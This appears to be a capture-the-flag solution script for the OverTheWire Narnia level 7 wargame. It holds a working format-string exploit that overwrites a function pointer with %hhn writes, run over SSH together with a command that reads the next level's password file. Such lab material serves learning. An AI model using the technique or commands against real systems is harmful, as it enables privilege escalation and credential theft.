// OverTheWire Narnia level 7 -> 8: snprintf(buffer, 128, argv[1]) format-string
// write to the function pointer ptrf (below buffer at ebp-0x84, unreachable by
// a plain overflow, reachable by %n). The program leaks hackedfunction()
// (0x804930f) and &ptrf. A gdb stack dump shows %1$ = the saved goodfunction
// value and %2$ = buffer[0:4], so the four addresses placed at the start of the
// format string are read as %2$..%5$ and written through with %hhn. The value
// 0x0804930f is written byte-by-byte (0f 93 04 08) with cumulative widths so a
// huge single %n write (which snprintf truncates) is never needed.
let host = "narnia.labs.overthewire.org"
let port = 2226
let s = ssh_connect(host, "narnia7", "PASSWORD", port)

let payload = p32(0xffffdb28) + p32(0xffffdb29) + p32(0xffffdb2a) + p32(0xffffdb2b) + "%2$255c%2$hhn%3$132c%3$hhn%4$113c%4$hhn%5$4c%5$hhn"
write("n7p.bin", payload)
ssh_upload(s, "n7p.bin", "/tmp/n7p")
ssh_exec(s, "printf 'cat /etc/narnia_pass/narnia8\\n' > /tmp/n7cmd")

let out = ssh_exec(s, "python3 -c 'import os; os.execv(\"/narnia/narnia7\", [\"/narnia/narnia7\", open(\"/tmp/n7p\",\"rb\").read()])' < /tmp/n7cmd")
print(out.stdout)
if out.stderr != "" then
    print("stderr: " + out.stderr)
end

ssh_close(s)
